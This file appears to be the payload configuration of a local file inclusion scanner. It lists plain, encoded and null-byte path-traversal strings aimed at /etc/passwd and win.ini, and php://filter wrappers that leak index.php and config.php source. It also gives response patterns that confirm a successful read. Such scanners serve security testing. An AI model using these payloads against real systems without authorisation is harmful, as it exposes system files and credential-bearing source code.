LFI_PATTERNS = {
    # payload groups allow easier expansion
    "payloads": {

        "linux_basic": [
            r"/../../../../etc/passwd",
            r"/../../../../../etc/passwd",
            r"/../../../../../../etc/passwd"
        ],

        "linux_encoded": [
            r"/..%2f..%2f..%2f..%2fetc/passwd",
            r"/..%252f..%252f..%252f..%252fetc/passwd",
            r"/..%c0%af..%c0%af..%c0%afetc/passwd"
        ],

        "windows_basic": [
            r"/../../../../windows/win.ini",
            r"/../../../../../../windows/win.ini"
        ],

        "nullbyte": [
            r"/../../../../etc/passwd%00",
            r"/../../../../windows/win.ini%00"
        ],

        "wrapper": [
            r"/php://filter/convert.base64-encode/resource=index.php",
            r"/php://filter/convert.base64-encode/resource=config.php"
        ]
    },

    # patterns used to confirm LFI
    "extract": {

        "linux_passwd": [
            r"root:x:0:0:",
            r"/bin/bash",
            r"/bin/sh"
        ],

        "windows_ini": [
            r"\[fonts\]",
            r"\[extensions\]",
            r"; for 16-bit app support"
        ],

        "php_source": [
            r"PD9waHA",  # base64 encoded <?php
        ]
    },

    "confidence": {
        "linux_passwd": 1.0,
        "windows_ini": 1.0,
        "php_source": 0.9
    }
}